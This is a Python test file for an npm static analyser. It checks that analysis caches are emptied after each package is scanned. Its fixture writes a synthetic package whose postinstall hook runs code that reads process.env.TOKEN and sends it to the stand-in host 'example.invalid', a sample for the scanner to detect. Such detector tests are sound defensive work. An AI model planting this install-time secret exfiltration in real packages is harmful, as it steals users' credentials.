"""When the analysis of one package finishes, the caches holding source and trees must be empty."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any, cast

from hyena_sast import analyzer, code_context, npm_patterns, npm_runtime
from hyena_sast import npm_jsast as jsast

_SAMPLE = (
    "const https = require('https');\n"
    "function send(a) { const t = process.env.TOKEN; "
    "return https.request({host: 'example.invalid', path: '/' + t + a}); }\n"
    "module.exports = send;\n"
)


def _package(root: Path) -> Path:
    root.mkdir()
    manifest = {
        "name": "syn",
        "version": "1.0.0",
        "main": "index.js",
        "scripts": {"postinstall": "node index.js"},
    }
    (root / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    (root / "index.js").write_text(_SAMPLE, encoding="utf-8")
    return root


def _sizes() -> dict[str, int]:
    sizes: dict[str, int] = {}
    for module in (jsast, npm_patterns, npm_runtime, code_context):
        for name, value in vars(module).items():
            if name in analyzer._STATIC_CACHES:
                continue
            info = getattr(value, "cache_info", None)
            if callable(info):
                sizes[f"{module.__name__}.{name}"] = cast(Any, info()).currsize
    return sizes


def _findings(report) -> list[str]:
    return sorted(json.dumps(x, default=str, sort_keys=True) for x in report.findings)


def test_caches_are_empty_after_analyzing_a_package(tmp_path: Path) -> None:
    package = _package(tmp_path / "pkg")
    analyzer.release_package_caches()
    assert _findings(analyzer.analyze_package_dir(package))
    leftover = {name: size for name, size in _sizes().items() if size}
    assert leftover == {}


def test_release_clears_filled_caches_and_keeps_results_identical(tmp_path: Path) -> None:
    package = _package(tmp_path / "pkg")
    jsast._tree(_SAMPLE)
    assert any(_sizes().values())
    analyzer.release_package_caches()
    assert not any(_sizes().values())
    first = _findings(analyzer.analyze_package_dir(package))
    assert first == _findings(analyzer.analyze_package_dir(package))
